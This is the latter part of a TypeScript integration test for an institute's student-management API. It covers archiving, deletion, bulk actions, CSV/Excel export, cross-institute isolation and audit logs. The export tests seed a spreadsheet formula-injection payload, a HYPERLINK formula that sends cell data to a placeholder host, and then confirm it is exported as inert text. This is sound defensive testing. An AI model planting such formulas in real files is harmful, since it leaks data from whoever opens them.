        else if (text.startsWith('40')) state.now = 'open';
        else if (text.startsWith('44')) state.now = 'refused';
        else if (text.startsWith('41')) state.now = 'closed';
      });
      ws.on('close', () => (state.now = state.now === 'refused' ? 'refused' : 'closed'));
      ws.on('error', () => (state.now = 'error'));
      return state;
    };
    const until = async (state: { now: string }, wanted: string[]) => {
      for (let i = 0; i < 100 && !wanted.includes(state.now); i++) await new Promise((r) => setTimeout(r, 50));
      return state.now;
    };
    const [socket, other] = [connect(session.token), connect(A.admin)];
    same('a student is connected, and so is an administrator', [await until(socket, ['open', 'refused', 'closed']), await until(other, ['open', 'refused', 'closed'])], ['open', 'open']);

    const overview = async () => JSON.stringify((await call('GET', '/api/org-admin/overview', A.admin)).json).match(/"students":(\d+)/)?.[1];
    /** Where the rest of the application looks for students. */
    const whereFound = async () => {
      const audience = await inA(() => User.find(instituteStudentFilter({ classLevel: 'Class 10', batch: 'Morning' })).select('_id').lean());
      const [roster, schedule, classmates] = await Promise.all([
        call('GET', '/api/teacher/students?classLevel=10', A.teacher),
        call('GET', '/api/schedule/students?classLevel=10&batch=Morning', A.teacher),
        call('GET', '/api/students?q=Archie', A.admin),
      ]);
      return [JSON.stringify(audience).includes(arc), ...[roster, schedule, classmates].map((r) => r.raw.includes('Archie'))].join();
    };
    const open = { found: await whereFound(), ward: await ward(), enrolled: Number(await overview()) };
    // Attendance is not in this institute's plan, so a parent is refused it either way.
    const shown = ['true,true,true,true', 'listed 200,403,200'];
    same('before: in every list, and shown to the parent', [open.found, open.ward], shown);
    const archive = (id: string, body: unknown = {}, token = A.admin) => call('POST', `/api/students/${id}/archive`, token, body);
    const restore = (id: string, token = A.admin) => call('POST', `/api/students/${id}/restore`, token, {});
    refused('a reason in one’s own words', await archive(arc, { reason: 'moved away' }), 400, 'INVALID_FIELDS', 'reason');
    const gone = await archive(arc, { reason: 'transferred' });
    is('archived', gone, 200, gone.json?.status === 'transferred' && gone.json.archivedAt);
    const entry = await call('GET', `/api/students/${arc}`, A.admin);
    same('who did it is on their page', entry.json?.archivedBy?.name, 'Admin a');
    same('their open connection ends, and nobody else’s', [await until(socket, ['closed']), other.now], ['closed', 'open']);
    same('it cannot be opened again', await until(connect(session.token), ['refused', 'closed', 'open']), 'refused');
    is('their session is over', await call('GET', '/api/users/me', session.token), 401);
    is('  … and cannot be renewed', await call('POST', '/api/auth/refresh', undefined, { refreshToken: session.refreshToken }), 401);
    refused('signing in says why', await signIn('arc@wave2.test'), 403, 'ACCOUNT_ARCHIVED');
    t.check('  … only to someone who knows the password', (await signIn('arc@wave2.test', 'Wrong-password-1!')).json?.code !== 'ACCOUNT_ARCHIVED');
    const after = await stored(arc);
    same('no phone of theirs is notified', [await col('pushdevices').countDocuments({ userId: new ObjectId(arc) }), after?.pushToken], [0, undefined]);
    same('they are in no list, and closed to the parent', [await whereFound(), await ward()], ['false,false,false,false', 'not listed 404,404,404']);
    same('one fewer is enrolled', open.enrolled - Number(await overview()), 1);
    refused('another parent cannot ask for them', await parentOf('par-late', 'ARC', '9822222222'), 400, 'WARD_NOT_VERIFIED');
    for (const [what, method, url, body] of [
      ['edit', 'PUT', `/api/users/${arc}`, { name: 'Changed' }],
      ['approve', 'PUT', `/api/users/${arc}/approve`, { empCode: 'ARC-2', classLevel: '10', batch: 'Morning' }],
      ['reject', 'PUT', `/api/users/${arc}/reject`, {}],
    ] as [string, string, string, object][]) refused(`the older screens cannot ${what} them`, await call(method, url, A.admin, body), 409, 'STUDENT_ARCHIVED');
    same('  … and everything about them is kept', [(await stored(arc))?.name, (await stored(arc))?.batch, (await stored(arc))?.guardians?.length], ['Archie', 'Morning', 1]);
    is('archived again: nothing changes', await archive(arc), 200, String((await stored(arc))?.archivedAt) === String(after?.archivedAt));
    is('  … except a corrected reason', await archive(arc, { reason: 'alumni' }), 200, JSON.parse(said[said.length - 1]).status === 'alumni');
    is('their details can still be corrected', await patch(arc, { phone: '9777777778' }), 200);
    const back = await restore(arc);
    is('restored', back, 200, back.json?.status === 'active' && back.json.archivedAt === null);
    const restored = await stored(arc);
    same('  … with no trace of having left', ['archivedAt', 'archivedBy', 'studentStatus'].filter((f) => f in (restored ?? {})), []);
    same('  … in every list, and to the parent', [await whereFound(), await ward()], shown);
    is('  … with the password they had', await signIn('arc@wave2.test'), 200);
    is('  … but not the old session', await call('GET', '/api/users/me', session.token), 401);
    is('restoring someone who is here changes nothing', await restore(arc), 200);
    refused('a registration is not archived', await archive(ids.p1), 409, 'STUDENT_NOT_ENROLLED');
    refused('  … nor a refused one', await archive(ids.r1), 409, 'STUDENT_NOT_ENROLLED');
    const invitee = await create('invitee', { access: 'invite' });
    await archive(invitee.json.student.id);
    is('an invitation cannot be accepted while archived', await accept(invitee.json.invite.link), 400);
    await restore(invitee.json.student.id);
    is('  … and can afterwards', await accept(invitee.json.invite.link), 200);
    other.ws.terminate();
    sockets.close();

    // Their batch was deleted while they were away.
    const doomed = await call('POST', '/api/schedule/batches', A.admin, { name: 'Doomed', classLevels: ['10'] });
    const away = await made('away', { classLevel: '10', batch: 'Doomed' });
    await archive(away);
    is('a batch nobody enrolled is in can be deleted', await call('DELETE', `/api/schedule/batches/${doomed.json?._id}`, A.admin), 200);
    refused('its student is not restored into nothing', await restore(away), 409, 'BATCH_NOT_IN_CLASS');
    await patch(away, { batch: 'Evening' });
    is('  … but is, once placed', await restore(away), 200);

    /* ══ The plan's limit ═══════════════════════════════════════════════════ */
    t.section('T-7  the plan’s limit');
    const enrolled = () => col('users').countDocuments({ orgId: A.org, role: 'student', status: 'approved', archivedAt: null });
    const [z1, z2, z3] = [await made('z1'), await made('z2'), await made('z3')];
    for (const id of [z1, z2, z3]) await archive(id);
    is('room for one more', await limits(A.org, (await enrolled()) + 1), 200);
    const rush = await Promise.all([1, 2, 3, 4, 5].map((i) => create(`rush${i}`)));
    const limitCode = rush.find((r) => r.status !== 201)?.json?.code;
    t.check('five at once: one is created', rush.filter((r) => r.status === 201).length === 1 && Boolean(limitCode) && rush.every((r) => r.status === 201 || r.json?.code === limitCode), rush.map(say).join(' | '));
    const full1 = await restore(z1);
    t.check('nobody is restored over it', full1.status >= 400 && full1.json?.code === limitCode && Boolean((await stored(z1))?.archivedAt), say(full1));
    await limits(A.org, (await enrolled()) + 2);
    const three = await call('POST', '/api/students/bulk', A.admin, { ids: [z1, z2, z3], action: 'restore' });
    t.check('three into two places: none', three.json?.code === limitCode && (await col('users').countDocuments({ empCode: /^Z\d$/, archivedAt: { $ne: null } })) === 3, say(three));
    const two = await call('POST', '/api/students/bulk', A.admin, { ids: [z1, z2], action: 'restore' });
    is('two into two places: both', two, 200, two.json?.updated === 2);
    await archive(z1);
    is('archiving frees a place', await create('freed'), 201);
    await limits(A.org, 5000);

    /* ══ Deleting ═══════════════════════════════════════════════════════════ */
    t.section('T-7  deleting a student');
    const remove = (id: string, token = A.admin) => call('DELETE', `/api/students/${id}`, token);
    const oops = await made('oops', { name: 'Oops Mistake' });
    refused('someone enrolled is archived first', await remove(oops), 409, 'STUDENT_NOT_ARCHIVED');
    refused('someone waiting is answered first', await remove(ids.p1), 409, 'STUDENT_NOT_ARCHIVED');
    await archive(oops);
    const oid = new ObjectId(oops);
    for (const { key, model: m, path: field } of STUDENT_RECORDS) {
      const [top, leaf] = field.split('.');
      // As the application stores it: some keep the id as text.
      const value = m.schema.path(field).cast(field === 'name' ? 'Oops Mistake' : oid);
      const { insertedId } = await m.collection.insertOne({ orgId: A.org, tag: 'wave2', [top]: leaf ? [{ [leaf]: value }] : value });
      const r = await remove(oops);
      t.check(`one of their ${key} keeps them`, r.status === 409 && r.json?.code === 'STUDENT_HAS_RECORDS' && JSON.stringify(r.json.records) === JSON.stringify({ [key]: 1 }), say(r));
      await m.collection.deleteOne({ _id: insertedId });
    }
    const revoked = await col('guardianlinks').insertOne({ orgId: A.org, studentId: oid, parentId: new ObjectId(), status: 'revoked' });
    const foreign = await col('attempts').insertOne({ orgId: B.org, userId: oid });
    for (const { model: m, path: field } of STUDENT_BELONGINGS) {
      await m.collection.insertMany([
        { orgId: A.org, [field]: oid, installationId: 'x1', token: 't1', tag: 'wave2' },
        { orgId: A.org, [field]: new ObjectId(arc), installationId: 'x2', token: 't2', tag: 'wave2' },
      ]);
    }
    const deleted = await remove(oops);
    is('with nothing on record they are deleted', deleted, 204, deleted.raw === '' && !(await stored(oops)));
    const left = await Promise.all(STUDENT_BELONGINGS.map(({ model: m, path: field }: any) => Promise.all([m.collection.countDocuments({ tag: 'wave2', [field]: oid }), m.collection.countDocuments({ tag: 'wave2' })])));
    same('  … with what was only theirs, and nobody else’s', left, left.map(() => [0, 1]));
    for (const { model: m } of STUDENT_BELONGINGS) await m.collection.deleteMany({ tag: 'wave2' });
    await col('guardianlinks').deleteOne({ _id: revoked.insertedId });
    await col('attempts').deleteOne({ _id: foreign.insertedId });
    is('a second time there is nobody', await remove(oops), 404);
    is('a rejected registration can be deleted', await remove(ids.r1), 204);
    is('their code and email are free again', await create('oops'), 201);

    /* ══ Many at once ═══════════════════════════════════════════════════════ */
    t.section('T-7  many at once');
    const bulk = (body: Record<string, unknown>, token = A.admin) => call('POST', '/api/students/bulk', token, body);
    const [m1, m2, m3] = [await made('m1'), await made('m2', { classLevel: '10', batch: 'Evening' }), await made('m3', { classLevel: 'dropper', batch: 'Morning' })];
    const bStudent = shared.json.student.id;
    const skips = (r: Res) => Object.fromEntries((r.json?.skipped ?? []).map((s: any) => [s.id, s.code]));
    const strangers = { [bStudent]: 'NOT_FOUND', [NOBODY]: 'NOT_FOUND', nonsense: 'NOT_FOUND' };
    const sorted = (o: object) => Object.entries(o).sort(([a], [b]) => a.localeCompare(b));
    const did = (label: string, r: Res, updated: number, skipped: object) =>
      t.check(label, r.status === 200 && r.json?.updated === updated && JSON.stringify(sorted(skips(r))) === JSON.stringify(sorted(skipped)), say(r));
    const teacherId = String((await col('users').findOne({ email: 'teacher-a@wave2.test' }))?._id);
    did('moved to one class and batch', await bulk({ action: 'move', ids: [m1, m2, m3, ...Object.keys(strangers), teacherId], classLevel: '10', batch: 'morning' }), 3, { ...strangers, [teacherId]: 'NOT_FOUND' });
    same('  … all of them', (await Promise.all([m1, m2, m3].map(stored))).map((s) => `${s?.classLevel} ${s?.batch}`), Array(3).fill('Class 10 Morning'));
    refused('to a batch that class does not have: nobody', await bulk({ action: 'move', ids: [m1, m2], classLevel: 'dropper', batch: 'Evening' }), 400, 'BATCH_NOT_IN_CLASS', 'batch');
    await patch(m3, { classLevel: 'dropper', batch: 'Morning' });
    did('to another batch of the class each is in', await bulk({ action: 'move', ids: [m1, m2, m3], batch: 'Evening' }), 2, { [m3]: 'BATCH_NOT_IN_CLASS' });
    did('to another year', await bulk({ action: 'move', ids: [m1, m2, m3], academicYearId: y27 }), 3, {});
    did('where they are already', await bulk({ action: 'move', ids: [m1, m2], batch: 'Evening' }), 2, {});
    did('archived, with why', await bulk({ action: 'archive', ids: [m1, m2, ids.p1, bStudent], reason: 'alumni' }), 2, { [ids.p1]: 'STUDENT_NOT_ENROLLED', [bStudent]: 'NOT_FOUND' });
    did('those already archived are named', await bulk({ action: 'archive', ids: [m1, m3] }), 1, { [m1]: 'STUDENT_ARCHIVED' });
    did('invited: only who is here and has no password', await bulk({ action: 'invite', ids: [m1, l2, arc, ids.p1] }), 1, { [m1]: 'STUDENT_ARCHIVED', [arc]: 'ALREADY_ACTIVE', [ids.p1]: 'STUDENT_NOT_ENROLLED' });
    did('restored: only who is archived', await bulk({ action: 'restore', ids: [m1, m2, m3, l2, ids.p1] }), 3, { [l2]: 'STUDENT_NOT_ARCHIVED', [ids.p1]: 'STUDENT_NOT_ARCHIVED' });
    refused('501 at a time', await bulk({ action: 'archive', ids: Array.from({ length: 501 }, () => String(new ObjectId())) }), 400, 'INVALID_FIELDS', 'ids');
    const bulkTeacher = await bulk({ action: 'archive', ids: [teacherId] });
    did('a teacher is not a student', bulkTeacher, 0, { [teacherId]: 'NOT_FOUND' });

    /* ══ Downloads ══════════════════════════════════════════════════════════ */
    t.section('T-12  the student list as a file');
    await col('users').deleteMany({ orgId: A.org, role: 'student' });
    const evil = '=HYPERLINK("http://x.invalid/?"&A1,"Click")';
    await made('e1', { name: evil, empCode: '@SUM(1)', classLevel: '10', batch: 'Evening', phone: '+91 98000 11111', dateOfBirth: '2010-12-31', gender: 'male', guardians });
    await made('e2', { name: 'अदिति, "Adi" शर्मा', empCode: '-5+5', phone: '9800022222', academicYearId: null });
    await archive(await made('e3', { name: 'Gone' }), { reason: 'transferred' });
    const download = async (query: string, token = A.admin) => {
      const r = await fetch(`http://127.0.0.1:${port}/api/students/export?${query}`, { headers: { Authorization: `Bearer ${token}` } });
      return { status: r.status, headers: r.headers, body: Buffer.from(await r.arrayBuffer()) };
    };
    const csv = await download('');
    const today = new Date().toISOString().slice(0, 10);
    const lines = csv.body.toString('utf8').split('\r\n');
    same('a CSV file, with a name', [csv.status, csv.headers.get('content-type'), csv.headers.get('content-disposition'), csv.headers.get('cache-control')], [200, 'text/csv; charset=utf-8', `attachment; filename="students-${today}.csv"`, 'no-store']);
    same('that Excel reads as UTF-8', [...csv.body.subarray(0, 3)], [0xef, 0xbb, 0xbf]);
    same('with these columns', lines[0].slice(1), 'Student code,Name,Email,Phone,Class,Batch,Academic year,Status,Date of birth,Gender,Added on,Guardian 1 name,Guardian 1 relation,Guardian 1 phone,Guardian 1 email,Guardian 2 name,Guardian 2 relation,Guardian 2 phone,Guardian 2 email');
    same('a name that is a formula is text, the main guardian is first', lines[1], `'@SUM(1),"'=HYPERLINK(""http://x.invalid/?""&A1,""Click"")",e1@wave2.test,+91 98000 11111,Grade Ten,Evening,2026-27,active,2010-12-31,male,${today},Mina Rao,Mother,9822222222,mina@wave2.test,Ravi Rao,Father,+91 98111 11111,`);
    same('names in any script', lines[2], `'-5+5,"अदिति, ""Adi"" शर्मा",e2@wave2.test,9800022222,Class 5,,,active,,,${today},,,,,,,,`);
    same('and nobody who is not on the list', lines.slice(3), ['']);
    same('the list’s filters apply', (await download('archived=only&sort=empCode')).body.toString('utf8').split('\r\n').slice(1).map((l) => l.split(',')[1]).filter(Boolean), ['Gone']);
    const xlsx = await download('format=xlsx&archived=include');
    const workbook = new ExcelJS.Workbook();
    await workbook.xlsx.load(xlsx.body);
    const cells: any[] = [];
    workbook.worksheets[0].eachRow((row: any) => row.eachCell((cell: any) => cells.push(cell)));
    same('an Excel file of the same', [xlsx.status, xlsx.headers.get('content-disposition'), workbook.worksheets[0].rowCount, workbook.worksheets[0].getCell('B2').value], [200, `attachment; filename="students-${today}.xlsx"`, 4, `'${evil}`]);
    t.check('  … in which no cell is a formula', cells.length > 30 && cells.every((c) => !c.formula && c.type !== ExcelJS.ValueType.Formula && c.type !== ExcelJS.ValueType.Hyperlink));
    refused('an unknown filter is not an export of everyone', await call('GET', '/api/students/export?clas=10', A.admin), 400, 'INVALID_FILTER', 'clas');
    refused('nor is an unknown format', await call('GET', '/api/students/export?format=pdf', A.admin), 400, 'INVALID_FILTER', 'format');
    await col('users').insertMany(Array.from({ length: EXPORT_ROWS }, (_, i) => ({ name: `Many ${i}`, email: `many${i}@wave2.test`, password: 'x', role: 'student', status: 'approved', accountType: 'INSTITUTE_STUDENT', orgId: A.org, classLevel: 'Class 5' })));
    const tooMany = await call('GET', '/api/students/export', A.admin);
    refused('more than a file holds', tooMany, 413, 'EXPORT_TOO_LARGE');
    is('  … can be exported in parts', await call('GET', '/api/students/export?classLevel=10', A.admin), 200);
    await col('users').deleteMany({ email: /^many\d+@/ });
    const exporter = holders.get('students.export');
    let exports = 0;
    while (exports <= EXPORT_MAX && (await download('', exporter)).status === 200) exports++;
    refused('a script that keeps exporting has to wait', await call('GET', '/api/students/export', exporter), 429, 'TOO_MANY_EXPORTS');
    is('  … a colleague does not', await call('GET', '/api/students/export', A.admin), 200);

    t.section('T-12  an exam’s results as a file');
    const e1 = await col('users').findOne({ email: 'e1@wave2.test' });
    const exam = await inA(() => model('Exam').create({ title: 'Exam', classLevel: '10', createdBy: teacherId, totalDurationMins: 30 }));
    await col('attempts').insertOne({ orgId: A.org, examId: (exam as any)._id, userId: e1?._id, status: 'submitted', totalScore: -4, maxScore: 100, percentage: -4, rankInTest: 1, resultPublished: true, submittedAt: new Date('2026-06-01T10:00:00Z') });
    const results = await call('GET', `/api/reports/exams/${(exam as any)._id}/results.csv`, A.admin);
    same('the formula is text, the negative mark is a number', results.raw, [
      'rank,name,email,class,batch,status,published,totalScore,maxScore,percentage,submittedAt',
      `1,"'=HYPERLINK(""http://x.invalid/?""&A1,""Click"")",e1@wave2.test,Class 10,Evening,submitted,yes,-4,100,-4,2026-06-01T10:00:00.000Z`,
    ].join('\n'));

    /* ══ Other institutes ═══════════════════════════════════════════════════ */
    t.section('T-10  only one’s own institute');
    const fingerprint = async () => {
      const rows = await Promise.all(['users', 'academicyears', 'batches', 'attempts', 'offlineresults'].map((name) => col(name).find({ orgId: A.org }).sort({ _id: 1 }).toArray()));
      return createHash('sha256').update(JSON.stringify(rows)).digest('hex');
    };
    const target = String(e1?._id);
    const was = await fingerprint();
    const attempts: [string, string, unknown?][] = [
      ['GET', `/api/students/${target}`],
      ['PATCH', `/api/students/${target}`, { name: 'Hijack' }],
      ['PATCH', `/api/students/${target}`, { email: 'hijack@wave2.test', empCode: 'HIJACK' }],
      ['POST', `/api/students/${target}/archive`, { reason: 'alumni' }],
      ['POST', `/api/students/${target}/restore`, {}],
      ['DELETE', `/api/students/${target}`],
      ['PATCH', `/api/academic-years/${y26id}`, { label: 'Hijack' }],
      ['POST', `/api/academic-years/${y26id}/make-current`, {}],
    ];
    for (const [method, url, body] of attempts) {
      const wanted = await call(method, url, B.admin, body);
      const unknown = await call(method, url.replace(/[0-9a-f]{24}/, NOBODY), B.admin, body);
      const named = await call(method, url, B.admin, body, { 'X-Org-Id': A.org });
      t.check(`${method} ${url.replace(/[0-9a-f]{24}/, ':id')} of another: as if it did not exist`, wanted.status === 404 && wanted.raw === unknown.raw && named.status >= 400 && !named.raw.includes('e1@wave2'), `${say(wanted)} | ${say(unknown)} | ${say(named)}`);
    }
    for (const action of ['move', 'archive', 'restore', 'invite']) did(`${action}, many at once`, await bulk({ action, ids: [target], ...(action === 'move' ? { classLevel: '5' } : {}) }, B.admin), 0, { [target]: 'NOT_FOUND' });
    const theirList = await Promise.all(['', 'archived=include&pageSize=100', 'q=e1', 'batch=Evening', `academicYearId=${y26id}`].map((q) => list(q, B.admin)));
    t.check('a list is of one’s own', theirList.every((r) => r.status === 200 && !/"(e\d|name)@wave2|e1@|e2@|e3@/.test(r.raw)) && theirList[0].json.total === 1, theirList.map(say).join(' | '));
    const theirFile = await download('archived=include', B.admin);
    t.check('and so is a file', theirFile.status === 200 && theirFile.body.toString().includes('asha-b@') && !/e[123]@wave2/.test(theirFile.body.toString()), theirFile.body.toString().slice(0, 300));
    same('years too', (await call('GET', '/api/academic-years', B.admin)).json.items.map((y: any) => y.id), [yB]);
    for (const [label, r] of [
      ['in a new student', await create('x1', { orgId: A.org }, B.admin)],
      ['in a change', await patch(bStudent, { orgId: A.org }, B.admin)],
      ['in a guardian', await patch(bStudent, { guardians: [{ ...guardians[0], org_id: A.org }] }, B.admin)],
      ['in a move', await bulk({ action: 'move', ids: [bStudent], classLevel: '5', orgId: A.org }, B.admin)],
      ['in a year', await year('2040-41', { orgId: A.org }, B.admin)],
      ['in an address', await call('GET', `/api/students/export?orgId=${A.org}`, B.admin)],
    ] as [string, Res][]) refused(`an institute cannot be named: ${label}`, r, 400, 'TENANT_FIELD_REJECTED');
    same('after all of that, nothing in the first institute has changed', await fingerprint(), was);

    /* ══ What is said and logged ════════════════════════════════════════════ */
    t.section('what leaves');
    const everything = said.join('\n').replace('"password":"This field is not known here."', '');
    const stray = /"(password|tokenVersion|pushToken|inviteTokenHash|passwordResetToken|firebaseUid|orgId|_id|__v|roleIds|accountType)"/.exec(everything);
    t.check(`${said.length} answers: no credential, and nothing internal`, !stray && !/\$2[aby]\$/.test(everything), String(stray?.[0]));
    const logs = await col('auditlogs').find({ action: /^(students|academic-years)\./ }).toArray();
    const actions = [...new Set(logs.map((l) => l.action))].sort();
    same('every action is in the audit log', actions, [
      'academic-years.create', 'academic-years.make-current', 'academic-years.update',
      'students.archive', 'students.bulk.archive', 'students.bulk.invite', 'students.bulk.move', 'students.bulk.restore',
      'students.create', 'students.delete', 'students.export', 'students.restore', 'students.update',
    ]);
    t.check('  … with who, where and what it was done to', logs.every((l) => l.userId && l.orgId && (l.entityId || /bulk|export/.test(l.action))));
    const logged = JSON.stringify(logs.map((l) => l.metadata));
    t.check('  … and nothing about a person', !/@wave2|Asha|Bina|Archie|Rao|98\d{3}|token|http/i.test(logged), /.{40}(@wave2|Asha|Bina|Archie|Rao|98\d{3}|token|http).{40}/i.exec(logged)?.[0]);
    const exported = logs.filter((l) => l.action === 'students.export').map((l) => l.metadata);
    t.check('an export says how many, not whom', exported.length > 0 && exported.every((m) => Object.keys(m).sort().join() === 'filters,format,rows'), JSON.stringify(exported[0]));

    /* ══ Indexes ════════════════════════════════════════════════════════════ */
    t.section('the indexes');
    const script = (args: string[], env: Record<string, string> = {}) => {
      const r = spawnSync(process.execPath, ['-r', 'ts-node/register/transpile-only', 'scripts/student-indexes.ts', ...args], {
        cwd: REPO, encoding: 'utf8', timeout: 90_000,
        env: { ...process.env, PLATFORM_MONGODB_URI: uri, MONGO_URI: '', MONGODB_URI: '', LEGACY_DB_NAMES: '', ...env },
      });
      return { code: r.status, out: `${r.stdout}${r.stderr}` };
    };
    const ran = (label: string, r: { code: number | null; out: string }, code: number, text: RegExp) => t.check(label, r.code === code && text.test(r.out), `${r.code} ${r.out.slice(-500)}`);
    const indexNames = async () => [...(await col('users').indexes()), ...(await col('academicyears').indexes())].map((i) => i.name);
    const wanted = ['orgId_1_key_1', 'one_current_year_per_org', 'student_list'];
    same('starting the platform built none of them', (await indexNames()).filter((n) => wanted.includes(String(n))), []);
    ran('the plan connects to nothing', script([], { PLATFORM_MONGODB_URI: 'mongodb://127.0.0.1:9/test' }), 0, /nothing was connected to/);
    ran('the database has to be named', script(['--build']), 1, /REFUSED/);
    ran('the existing system’s is refused', script(['--build', '--database', 'test'], { MONGO_URI: 'mongodb://127.0.0.1:9/test' }), 1, /REFUSED.*existing system/);
    ran('checking only reads', script(['--check', '--database', 'test']), 0, /absent[^]*absent[^]*absent/);
    same('  … as it says', (await indexNames()).filter((n) => wanted.includes(String(n))), []);
    ran('they are built', script(['--build', '--database', 'test']), 0, /built[^]*built[^]*built/);
    ran('  … once', script(['--build', '--database', 'test']), 0, /present[^]*present[^]*present/);
    same('  … all three', (await indexNames()).filter((n) => wanted.includes(String(n))).sort(), [...wanted].sort());
    const racingKeys = await Promise.all([1, 2, 3, 4].map(() => year('2031-32')));
    same('four at once with one name: one year', racingKeys.map((r) => r.status).sort().join(), '201,409,409,409');
    const again = await Promise.all([y26id, y27, y26id, y27, y26id, y27].map((id) => current(id)));
    same('six made current at once: all succeed, one is', [again.map((r) => r.status).join(), (await nowCurrent()).length], ['200,200,200,200,200,200', 1]);
    const plan = JSON.stringify(await col('users').find({ orgId: A.org, role: 'student', accountType: { $ne: 'PUBLIC_LEARNER' }, status: 'approved', archivedAt: null, classLevel: { $in: ['Class 10'] }, batch: 'Evening' }).explain('queryPlanner'));
    t.check('the list uses its index', /"indexName":"student_list"/.test(plan), plan.slice(0, 600));

    t.section('deleting an institute');
    const preview = await call('GET', `/api/platform/orgs/${A.org}/deletion/preview`, owner);
    t.check('finds its academic years', preview.status === 200 && /academicyears/i.test(preview.raw), say(preview));
  } finally {
    await close();
  }
  t.report();
}

(process.argv.includes('--existing') ? existingSystem() : main()).then(
  () => process.argv.includes('--existing') && process.exit(0),
  (error) => {
    console.error('[student-wave2] FAILED:', error instanceof Error ? error.stack : error);
    process.exit(1);
  },
);
